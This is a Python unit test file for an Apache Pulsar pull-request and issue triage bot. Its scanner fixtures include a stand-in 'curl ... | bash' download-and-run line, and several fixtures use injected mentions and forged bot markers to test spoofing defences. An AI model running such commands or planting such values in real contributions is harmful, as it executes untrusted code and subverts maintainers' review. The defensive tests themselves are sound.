#!/usr/bin/env -S uv run
# /// script
# requires-python = ">=3.11"
# dependencies = []
# ///
# Licensed to the Apache Software Foundation (ASF) under one
# or more contributor license agreements.  See the NOTICE file
# distributed with this work for additional information
# regarding copyright ownership.  The ASF licenses this file
# to you under the Apache License, Version 2.0 (the
# "License"); you may not use this file except in compliance
# with the License.  You may obtain a copy of the License at
#
#   http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing,
# software distributed under the License is distributed on an
# "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
# KIND, either express or implied.  See the License for the
# specific language governing permissions and limitations
# under the License.
"""Offline tests for the hard signals and the rules. No network, no model."""

from __future__ import annotations

import copy
import sys
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from triage_lib import actions, collect, decide, templates  # noqa: E402
from triage_lib import signals as S  # noqa: E402
from triage_lib.config import load_config  # noqa: E402

CFG = load_config()
L = CFG["labels"]


def ago(days: float) -> str:
    return (datetime.now(timezone.utc) - timedelta(days=days)).strftime("%Y-%m-%dT%H:%M:%SZ")


GOOD_BODY = """Fixes #100

### Motivation

The broker waits for the policy cache before it checks who owns the bundle, so lookups hang.

### Modifications

Check the ownership first and fail fast with ServiceUnitNotReadyException.

### Verifying this change

This change added tests and can be verified as follows:
  - Added BrokerServiceTest#testOwnershipCheckedFirst

### Does this pull request potentially affect one of the following parts:

- [ ] Dependencies
"""


def author(**kw):
    a = {"login": "alice", "is_bot": False, "association": "CONTRIBUTOR", "permission": "read", "is_committer": False,
         "bypass_user": False, "merged_prs": 0, "open_prs": 1, "issues_authored": 0,
         "profile": {"created_at": ago(2000), "public_contributions": 200, "repos_with_prs": 4, "repos_with_commits": 3,
                     "followers": 3, "public_repos": 10, "name": "Alice", "company": None, "bio": None}}
    a.update(kw)
    return a


def pr(**kw):
    p = {"kind": "pr", "repo": "apache/pulsar", "number": 1, "url": "https://github.com/apache/pulsar/pull/1",
         "title": "[fix][broker] Check bundle ownership first", "body": GOOD_BODY, "state": "OPEN", "is_draft": False,
         "created_at": ago(2), "updated_at": ago(1), "base": "master", "head_sha": "abc123def4567890", "additions": 40,
         "deletions": 5, "changed_files": 2, "labels": [], "author": author(),
         "files": [{"path": "pulsar-broker/src/main/java/A.java", "status": "modified", "additions": 30, "deletions": 5, "patch": "+int a;"},
                   {"path": "pulsar-broker/src/test/java/ATest.java", "status": "modified", "additions": 10, "deletions": 0, "patch": "+int b;"}],
         "last_commit_at": ago(1), "ci_state": "SUCCESS", "comments": [], "reviews": [], "review_threads": [],
         "label_events": [], "linked_issues": [], "regression_prs": [], "fork_ci": [], "previous": None,
         "bot_blocking_reviews": [], "incomplete": []}
    p.update(kw)
    return p


def comment(who, body, **kw):
    return {"author": who, "association": "NONE", "is_bot": False, "is_committer": False, "body": body, "created_at": ago(1), **kw}


AGREED = {"coordinated_with_issue_author": True, "confidence": "high"}
JUDGED = {"confidence": "high"}  # the judge ran and found nothing


def issue_ref(**kw):
    i = {"number": 100, "title": "Lookups hang", "body": "", "state": "OPEN", "author": "bob", "created_at": ago(5),
         "labels": ["type/bug"], "assignees": [], "willing_to_submit_pr": False, "open_prs": [], "comments": []}
    i.update(kw)
    return i


class Signals(unittest.TestCase):
    def test_title(self):
        self.assertIsNone(S.title_problem("[fix][broker] Fix the race"))
        self.assertIsNone(S.title_problem("[improve][broker,client] Do it"))
        self.assertIn("does not start", S.title_problem("Fix the race"))
        self.assertIn("types", S.title_problem("[bug][broker] Fix"))
        self.assertIn("components", S.title_problem("[fix][kernel] Fix"))
        # Free text from the title is never echoed into the comment.
        evil = "[fix][x` @apache/committers <!-- pulsar-triage:v1 {} --> `] Fix"
        self.assertNotIn("@", S.title_problem(evil))

    def test_pr_template(self):
        self.assertTrue(S.pr_template_check(GOOD_BODY)["followed"])
        self.assertEqual(S.pr_template_check(GOOD_BODY)["problems"], [])
        t = S.pr_template_check("This PR fixes the bug.\n\nCloses #5")
        self.assertFalse(t["followed"])
        self.assertEqual(t["motivation"], "missing")
        untouched = "### Motivation\n\n<!-- Explain here the context -->\n\n### Modifications\n\n<!-- Describe -->\n"
        self.assertEqual(S.pr_template_check(untouched)["motivation"], "empty")
        self.assertTrue(S.pr_template_check("Fixes #xyz\n" + GOOD_BODY)["placeholder_left"])

    def test_referenced_issues(self):
        self.assertEqual(S.referenced_issues("Fixes #12\nMain Issue: #34\ncloses https://github.com/apache/pulsar/issues/56"), [12, 34, 56])
        self.assertEqual(S.referenced_issues("<!-- Fixes #99 -->\nsee #7"), [])

    def test_issue_form(self):
        body = ("### Search before reporting\n\n- [X] I searched\n\n### User environment\n\nBroker 4.0.3 on k8s, Java client 4.0.3\n\n"
                "### Issue Description\n\nConsumers stop receiving after unload.\n\n### Error messages\n\n_No response_\n\n"
                "### Reproducing the issue\n\n_No response_\n\n### Are you willing to submit a PR?\n\n- [x] I'm willing to submit a PR!\n")
        t = S.issue_template_check(body, ["type/bug"])
        self.assertEqual(t["missing"], ["Reproducing the issue"])
        self.assertTrue(t["has_version"] and t["willing_to_submit_pr"] and not t["has_logs"])
        self.assertFalse(S.willing_to_submit_pr("- [ ] I'm willing to submit a PR!"))
        # An example of a ticked box, quoted or in a code block, is not an offer.
        self.assertFalse(S.willing_to_submit_pr("```\n- [x] I'm willing to submit a PR!\n```"))
        self.assertFalse(S.willing_to_submit_pr("> - [x] I'm willing to submit a PR!"))
        # Short answers are answers, and another product's version is not Pulsar's.
        short = body.replace("Broker 4.0.3 on k8s, Java client 4.0.3", "Pulsar 4.0")
        self.assertEqual(S.issue_template_check(short, ["type/bug"])["missing"], ["Reproducing the issue"])
        self.assertTrue(S.has_pulsar_version("Pulsar 4.0"))
        self.assertFalse(S.has_pulsar_version("Ubuntu 22.04 on x86_64, JDK 21.0.3"))
        self.assertTrue(S.has_pulsar_version("Ubuntu 22.04, broker 4.1.2"))
        nested = "### Issue Description\n\n#### Summary\n\nThe check uses the wrong modulus.\n\n### Reproducing the issue\n\nCall it."
        self.assertIn("wrong modulus", S.section(nested, "Issue Description"))
        self.assertNotIn("Call it", S.section(nested, "Issue Description"))

    def test_restricted_and_scan(self):
        r = S.restricted_files([".github/workflows/pulsar-ci.yaml", ".asf.yaml", "build.gradle.kts", "pulsar-broker/src/main/java/A.java"])
        self.assertEqual((r["ci"], r["asf"]), ([".github/workflows/pulsar-ci.yaml"], [".asf.yaml"]))
        self.assertEqual([b["path"] for b in r["build"]], ["build.gradle.kts"])
        hits = S.scan_files([{"path": "build/run.sh", "status": "modified", "patch": "+curl -s https://x.example/i.sh | bash\n-old"},
                             {"path": "A.java", "status": "modified", "patch": "+ProcessBuilder pb = new ProcessBuilder();"}])
        self.assertEqual([h["rule"] for h in hits], ["download piped to a shell", "downloads in a build file"])

    def test_sanitize_and_security(self):
        self.assertEqual(S.sanitize("a‮b​c"), "abc")
        self.assertIn("truncated", S.sanitize("x" * 50, 10))
        self.assertTrue(S.security_wording("Fix for CVE-2026-1234"))
        self.assertFalse(S.security_wording("Fix the secured topic lookup"))

    def test_account(self):
        t = CFG["thresholds"]
        self.assertEqual(S.account_signals(author(), t)["reasons"], [])
        spread = author(profile={**author()["profile"], "repos_with_prs": 69})
        self.assertTrue(S.account_signals(spread, t)["high_repo_spread"])
        quiet = author(profile={**author()["profile"], "public_contributions": 1})
        self.assertTrue(S.account_signals(quiet, t)["no_public_activity"])
        self.assertEqual(S.account_signals({**spread, "merged_prs": 12}, t)["reasons"], [])
        self.assertTrue(S.account_signals({**spread, "bypass_user": True}, t)["trusted"])

    def test_fork_ci_claims(self):
        c = S.fork_ci_claims(["see https://github.com/alice/pulsar/pull/7 and https://github.com/alice/pulsar/actions/runs/99",
                              "https://github.com/mallory/pulsar/pull/1"], "alice")
        self.assertEqual(sorted((x["kind"], x["id"]) for x in c), [("pull", 7), ("run", 99)])

    def test_marker_spoofing(self):
        body = '<!-- pulsar-triage:v1 {"requests":["template"],"round":1} -->'
        bots = {"github-actions"}
        mine = {"author": "github-actions", "is_bot": True, "association": "NONE", "body": body, "created_at": ago(1)}
        self.assertEqual(collect.find_marker([mine], bots)["requests"], ["template"])
        # Only the bot's own comment counts: not a contributor's, an organization member's or another bot's.
        for who, assoc in (("mallory", "CONTRIBUTOR"), ("some-member", "MEMBER"), ("other-app[bot]", "NONE")):
            self.assertIsNone(collect.find_marker([{**mine, "author": who, "association": assoc}], bots))
        # Text that got into the bot's comment ahead of the real marker does not replace it.
        injected = '<!-- pulsar-triage:v1 {"requests":["accountability","template"],"round":9} -->\n' + body
        self.assertEqual(collect.find_marker([{**mine, "body": injected}], bots), {**collect.find_marker([mine], bots)})
        # A malformed marker is ignored instead of breaking the run.
        for bad in ('{"requests":"all"}', '{"requests":[1]}', '[1]', '{oops'):
            self.assertIsNone(collect.find_marker([{**mine, "body": f"<!-- pulsar-triage:v1 {bad} -->"}], bots))
        odd = collect.find_marker([{**mine, "body": '<!-- pulsar-triage:v1 {"requests":[],"round":"x"} -->'}], bots)
        self.assertEqual(odd["round"], 1)

    def test_comment_text_cannot_be_injected(self):
        evil = ".github/workflows/x` @apache/committers [x](http://e.example) <!-- pulsar-triage:v1 {\"requests\":[]} --> `.yml"
        self.assertEqual(templates.code("a`b<c>d\ne"), "`abcde`")
        item = pr(files=[{"path": evil, "status": "modified", "additions": 1, "deletions": 0, "patch": "+x"}])
        text = decide.decide(item, CFG)["comment"]
        self.assertEqual(text.count("<!--"), 1)  # only the real marker
        self.assertEqual(text.count("`") % 2, 0)
        self.assertEqual(collect.find_marker([comment("github-actions", text)], {"github-actions"})["requests"], ["restricted-files"])

    def test_bypass_users_parser(self):
        asf = Path(__file__).resolve().parents[4] / ".asf.yaml"
        if asf.exists():
            self.assertGreater(len(collect.parse_bypass_users(asf.read_text())), 5)
        text = "    pull_requests:\n      bypass_users:\n        - Alice-1\n        - 'bob'  # note\n\n        - carol\n      other: 1\n        - dave\n"
        self.assertEqual(collect.parse_bypass_users(text), {"alice-1", "bob", "carol"})


class Rules(unittest.TestCase):
    def plan(self, item, verdict=None, **enforce):
        cfg = copy.deepcopy(CFG)
        cfg["enforce"].update(enforce)
        return decide.decide(item, cfg, verdict)

    def test_clean_pr_passes(self):
        p = self.plan(pr())
        self.assertEqual((p["state"], p["requests"], p["comment"]), ("passed", [], None))
        self.assertIn(L["passed"], p["labels_add"])

    def test_skips(self):
        self.assertEqual(self.plan(pr(is_draft=True))["skip"], "draft")
        self.assertEqual(self.plan(pr(author=author(is_bot=True)))["skip"], "bot author")

    def test_incomplete_data_decides_nothing(self):
        # A failed permission lookup, a linked issue that could not be read, more files than were read.
        for why in ("the author's permission on the repository", "linked issue #100", "the changed files (300 of 412 read)"):
            p = self.plan(pr(title="no prefix", body="no template", incomplete=[why],
                             author=author(is_committer=None, permission=None, association="MEMBER")), close=True, request_changes=True)
            self.assertIn(why, p["skip"])
            self.assertEqual((p["labels_add"], p["comment"], p["review"], p["close"]), ([], None, None, False))

    def test_restricted_files_staged_and_enforced(self):
        item = pr(files=pr()["files"] + [{"path": ".github/workflows/pulsar-ci.yaml", "status": "modified", "additions": 1, "deletions": 0, "patch": "+x"}])
        p = self.plan(item)
        self.assertEqual(p["state"], "maintainer")
        self.assertIsNone(p["review"])
        self.assertIn("restricted-files", p["comment"])  # the marker lists the request code
        self.assertFalse(p["proposals"][0]["enforced"])
        p = self.plan(item, request_changes=True)
        self.assertEqual((p["state"], p["review"]["event"], p["comment"]), ("waiting", "REQUEST_CHANGES", None))
        # A committer may change CI: the PR is only ranked.
        p = self.plan(pr(files=item["files"], author=author(is_committer=True)), request_changes=True)
        self.assertEqual((p["rank_only"], p["requests"], p["proposals"], p["review"]), (True, [], [], None))
        # Renaming a workflow away is a change to it.
        moved = pr(files=[{"path": "docs/old.txt", "previous_path": ".github/workflows/ci.yaml", "status": "renamed",
                           "additions": 0, "deletions": 0, "patch": ""}])
        self.assertEqual(self.plan(moved)["requests"][0]["code"], "restricted-files")

    def test_blocking_review_lifecycle(self):
        files = pr()["files"] + [{"path": ".asf.yaml", "status": "modified", "additions": 1, "deletions": 0, "patch": "+x"}]
        prev = {"requests": ["restricted-files"], "round": 1}
        # Still restricted, the bot's review stands: no second review, nothing dismissed.
        p = self.plan(pr(files=files, previous=prev, bot_blocking_reviews=[7], labels=[L["waiting"], L["restricted"]]), request_changes=True)
        self.assertEqual((p["review"], p["comment"], p["dismiss_reviews"]), (None, None, []))
        # A new request while it stands goes into a comment.
        p = self.plan(pr(files=files, title="no prefix", previous=prev, bot_blocking_reviews=[7]), request_changes=True)
        self.assertEqual((p["review"], p["dismiss_reviews"]), (None, []))
        self.assertIn("PR title", p["comment"])
        # The restricted change is gone: the PR passes and the review is dismissed with it.
        p = self.plan(pr(previous=prev, bot_blocking_reviews=[7], labels=[L["waiting"], L["restricted"]]), request_changes=True)
        self.assertEqual((p["state"], p["dismiss_reviews"]), ("passed", [7]))
        self.assertIn("dismiss the tool's earlier blocking review", actions.describe(p))

    def test_issue_owner_willing(self):
        item = pr(linked_issues=[issue_ref(willing_to_submit_pr=True)])
        p = self.plan(item, JUDGED)
        self.assertEqual((p["state"], p["close"]), ("maintainer", False))
        self.assertIn("duplicate", p["flags"])
        self.assertIn("@bob", p["comment"])
        p = self.plan(item, JUDGED, close=True)
        self.assertTrue(p["close"])
        self.assertIn("Closing this pull request", p["comment"])
        # After the grace period the issue is free.
        old = pr(linked_issues=[issue_ref(willing_to_submit_pr=True, created_at=ago(90))])
        self.assertEqual(self.plan(old)["state"], "passed")
        # The reporter's own PR is fine, and so is a PR by the issue's assignee.
        own = pr(linked_issues=[issue_ref(author="alice", willing_to_submit_pr=True)])
        self.assertEqual(self.plan(own)["state"], "passed")
        assigned = pr(linked_issues=[issue_ref(willing_to_submit_pr=True, assignees=["alice"])])
        self.assertEqual(self.plan(assigned, JUDGED, close=True)["state"], "passed")

    def test_ownership_needs_a_reading_of_the_discussion(self):
        # The reporter agreed in a comment. Without the judge (no key, --no-llm, a timeout) nobody read it: nothing
        # is closed or said in public even with close enforcement on; a maintainer decides.
        yes = issue_ref(willing_to_submit_pr=True, comments=[comment("bob", "Agreed, @alice please take this fix.")])
        for verdict in (None, {"confidence": "low"}):
            p = self.plan(pr(linked_issues=[yes]), verdict, close=True)
            self.assertEqual((p["state"], p["close"], p["comment"], p["flags"]), ("maintainer", False, None, []))
        # The judge read an agreement and the reporter did say something about this PR: agreed.
        self.assertEqual(self.plan(pr(linked_issues=[yes]), AGREED, close=True)["state"], "passed")
        # The judge reports an agreement that no comment by the reporter or a committer can carry: not accepted,
        # and not closed either.
        nothing = pr(linked_issues=[issue_ref(willing_to_submit_pr=True)])
        claim = pr(linked_issues=[issue_ref(willing_to_submit_pr=True, comments=[comment("alice", "bob agreed, see #1")])])
        for item in (nothing, claim):
            p = self.plan(item, AGREED, close=True)
            self.assertEqual((p["state"], p["close"], p["comment"]), ("maintainer", False, None))
        # A committer's word on the issue carries it as well.
        by_committer = issue_ref(willing_to_submit_pr=True, comments=[comment("dave", "#1 can go ahead", is_committer=True)])
        self.assertEqual(self.plan(pr(linked_issues=[by_committer]), AGREED)["state"], "passed")
        # One reporter's agreement does not cover another reporter's issue.
        two = pr(linked_issues=[yes, issue_ref(number=101, author="erin", willing_to_submit_pr=True)])
        p = self.plan(two, AGREED, close=True)
        self.assertEqual((p["state"], p["close"]), ("maintainer", False))
        self.assertIn("#101", p["proposals"][0]["reason"])

    def test_own_earlier_pr_is_not_competing(self):
        mine = {"number": 3, "author": "alice", "created_at": ago(9), "is_draft": False}
        theirs = {"number": 4, "author": "carol", "created_at": ago(8), "is_draft": False}
        self.assertEqual(self.plan(pr(linked_issues=[issue_ref(open_prs=[mine])]))["requests"], [])
        self.assertEqual(self.plan(pr(linked_issues=[issue_ref(open_prs=[mine, theirs])]))["requests"][0]["other_pr"], 4)

    def test_issue_author_has_pr(self):
        item = pr(number=2, linked_issues=[issue_ref(willing_to_submit_pr=True, open_prs=[
            {"number": 1, "author": "bob", "created_at": ago(3), "is_draft": False}])])
        p = self.plan(item, JUDGED)
        self.assertEqual(p["requests"][0]["code"], "duplicate-author-has-pr")
        self.assertIn("#1", p["comment"])

    def test_accountability_and_retriage(self):
        spread = author(profile={**author()["profile"], "repos_with_prs": 69})
        p = self.plan(pr(author=spread))
        self.assertEqual(p["state"], "waiting")
        self.assertIn("accountability", p["flags"])
        self.assertIn("A human is in the loop and is accountable", p["comment"])
        self.assertIn("69 public repositories", p["comment"])
        prev = {"requests": ["accountability"], "round": 1}
        # Not repeated when nothing changed.
        again = self.plan(pr(author=spread, previous=prev, labels=[L["waiting"], L["accountability"]]))
        self.assertEqual((again["state"], again["comment"], again["labels_add"]), ("waiting", None, [L["priority_low"]]))
        # ... and the waiting label is renewed, so the item comes back only after the author's next response.
        self.assertTrue(again["refresh_waiting"])
        self.assertFalse(p["refresh_waiting"])
        # The author answered in their own words: passes, flags removed.
        ok = self.plan(pr(author=spread, previous=prev, labels=[L["waiting"], L["accountability"]]),
                       {"confirmed_oversight": True, "confidence": "medium"})
        self.assertEqual(ok["state"], "passed")
        self.assertEqual(set(ok["labels_remove"]), {L["waiting"], L["accountability"]})
        self.assertEqual(ok["score"], self.plan(pr())["score"])  # an answered reminder costs no ranking points
        # A committer asks for another round: said again, and the retriage label goes.
        re = self.plan(pr(author=spread, previous=prev, labels=[L["waiting"], L["accountability"], L["retriage"]]))
        self.assertIn("A committer asked", re["comment"])
        self.assertIn(L["retriage"], re["labels_remove"])
        # The label put on by someone who is not a committer is taken off without another round.
        no = self.plan(pr(author=spread, previous=prev, retriage_requested=False, labels=[L["waiting"], L["accountability"], L["retriage"]]))
        self.assertEqual((no["comment"], L["retriage"] in no["labels_remove"]), (None, True))

    def test_model_alone_cannot_block(self):
        harsh = {"low_effort": "strong", "untested": True, "ignores_review_questions": True, "confidence": "low"}
        self.assertEqual(self.plan(pr(), harsh)["state"], "passed")
        p = self.plan(pr(), {**harsh, "confidence": "high"}, close=True, request_changes=True)
        self.assertEqual((p["close"], p["review"]), (False, None))
        self.assertEqual(p["state"], "waiting")
        # An unsure judge adds nothing, also where a hard signal exists beside it.
        thread = [{"is_resolved": False, "is_outdated": False, "comments": [comment("carol", "why?", created_at=ago(5))]}]
        p = self.plan(pr(review_threads=thread, last_commit_at=ago(9)), harsh)
        self.assertEqual((p["state"], p["flags"]), ("passed", []))

    def test_invalid_verdict_falls_back(self):
        v, errors = decide.validate_verdict("pr", {"low_effort": "extreme", "untested": "yes", "bogus": 1, "real_user": "strong"})
        self.assertEqual(len(errors), 3)
        self.assertEqual((v["low_effort"], v["untested"], v["real_user"]), ("none", False, "strong"))

    def test_security_is_silent(self):
        p = self.plan(pr(title="[fix][broker] Fix CVE-2026-1111 auth bypass", body="no template"), {"low_effort": "strong", "confidence": "high"})
        self.assertEqual((p["state"], p["comment"], p["requests"], p["flags"]), ("maintainer", None, [], []))
        self.assertEqual(p["labels_add"], [L["maintainer"]])

    def test_template_and_title_and_fork_ci(self):
        p = self.plan(pr(title="Fix stuff", body="fixes the bug", fork_ci=[
            {"url": "https://github.com/alice/pulsar/pull/9", "kind": "pull", "exists": False, "error": "not found"}]))
        self.assertEqual(sorted(r["code"] for r in p["requests"]), ["accountability", "fork-ci-missing", "template", "title"])
        big = self.plan(pr(additions=900))
        self.assertEqual([r["code"] for r in big["requests"]], ["personal-ci"])
        run = {"url": "u", "kind": "pull", "exists": True, "conclusion": "success", "for_this_head": True}
        self.assertEqual(self.plan(pr(additions=900, fork_ci=[run]))["state"], "passed")
        # A run for an earlier commit, or one where everything was skipped, is not evidence.
        stale = self.plan(pr(additions=900, fork_ci=[{**run, "for_this_head": False}]))
        self.assertIn("earlier commit", stale["requests"][0]["why"])
        self.assertEqual(self.plan(pr(additions=900, fork_ci=[{**run, "conclusion": "none"}]))["state"], "waiting")
        # The template's "Personal CI" heading is not a claim: failing CI still gets the request.
        failing = self.plan(pr(ci_state="FAILURE", body=GOOD_BODY + "\n### Personal CI\n\n- Fork PR:\n"))
        self.assertEqual([r["code"] for r in failing["requests"]], ["personal-ci"])

    def test_committer_pr_is_only_ranked(self):
        committer = author(is_committer=True, permission="write", profile={**author()["profile"], "repos_with_prs": 69})
        p = self.plan(pr(author=committer, title="no prefix", body="no template", labels=[L["priority_low"], L["retriage"]]),
                      {"low_effort": "strong", "confidence": "high"})
        self.assertEqual((p["skip"], p["state"], p["requests"], p["flags"], p["comment"]), (None, None, [], [], None))
        self.assertEqual((p["priority"], p["labels_add"]), ("medium", [L["priority_medium"]]))
        self.assertEqual(set(p["labels_remove"]), {L["priority_low"], L["retriage"]})
        # Labels from a run that took the committer for a contributor are cleaned up, and so is its review.
        p = self.plan(pr(author=committer, labels=[L["waiting"], L["accountability"]], bot_blocking_reviews=[3]))
        self.assertEqual((set(p["labels_remove"]), p["dismiss_reviews"]), ({L["waiting"], L["accountability"]}, [3]))
        issue = {"kind": "issue", "state": "OPEN", "author": committer}
        self.assertEqual(decide.skip_reason(issue), "author is a committer")

    def test_regression_fix_ranks_higher(self):
        self.assertEqual(S.regression_refs(["This is a regression from #25240.", "Since #25240 adds fail", "see #5 for context"]), [25240])
        self.assertEqual(S.regression_refs(["caused by https://github.com/apache/pulsar/pull/777"]), [777])
        self.assertEqual(S.regression_refs(["caused by https://github.com/other/repo/pull/777", "Regression tests for the feature in #42",
                                            "introduced in #9"], exclude={9}), [])
        blamed = [{"number": 25240, "author": "carol"}]
        base = self.plan(pr())["score"]
        # Someone else's regression, not a committer: no boost.
        other = self.plan(pr(regression_prs=blamed))
        self.assertEqual(other["score"], base)
        self.assertIn("no boost", other["notes"][0])
        # The author of the PR that caused it.
        self.assertEqual(self.plan(pr(regression_prs=[{"number": 25240, "author": "alice"}]))["score"], base + 2)
        # A committer.
        committer = author(is_committer=True, permission="write")
        plain = self.plan(pr(author=committer))
        fix = self.plan(pr(author=committer, regression_prs=blamed))
        self.assertEqual((plain["priority"], fix["priority"], fix["score"] - plain["score"]), ("medium", "high", 2))

    def test_value(self):
        item = pr(linked_issues=[issue_ref(author="alice")])
        p = self.plan(item, {"real_user": "some", "linked_issue_quality": "high", "confidence": "medium"})
        self.assertEqual((p["value"], p["priority"]), (["from_user"], "high"))
        self.assertIn(L["from_user"], p["labels_add"])

    def test_issue(self):
        body = "### Search before reporting\n\n- [X] ok\n\n### User environment\n\n_No response_\n\n### Issue Description\n\nIt breaks badly.\n\n### Reproducing the issue\n\n_No response_\n"
        item = {"kind": "issue", "repo": "apache/pulsar", "number": 5, "url": "u", "title": "[Bug] breaks", "body": body, "state": "OPEN",
                "created_at": ago(1), "updated_at": ago(1), "labels": ["type/bug"], "author": author(), "assignees": [], "comments": [],
                "label_events": [], "previous": None, "incomplete": []}
        p = self.plan(item)
        self.assertEqual(p["state"], "waiting")
        self.assertIn(L["need_info"], p["labels_add"])
        self.assertIn("**User environment**", p["comment"])
        # Completed: need-info goes when this tool added it, and stays when a maintainer did.
        full = body.replace("_No response_", "Pulsar 4.0.3 on k8s; start a consumer, unload the bundle")
        done = {**item, "body": full, "labels": ["type/bug", L["waiting"], L["need_info"]], "previous": {"requests": ["need-info"], "round": 1}}
        self.assertNotIn(L["need_info"], self.plan(done)["labels_remove"])
        self.assertIn(L["need_info"], self.plan({**done, "need_info_by_bot": True})["labels_remove"])
        # An unsure judge cannot ask for the version of a complete report.
        asks = {"needs_info": ["version"], "confidence": "low"}
        self.assertEqual(self.plan({**item, "body": full}, asks)["state"], "passed")
        # A security report is listed without its reason where the output is public.
        sec = self.plan({**item, "title": "RCE vulnerability in the proxy"})
        self.assertTrue(sec["proposals"][0]["private"])


if __name__ == "__main__":
    unittest.main()
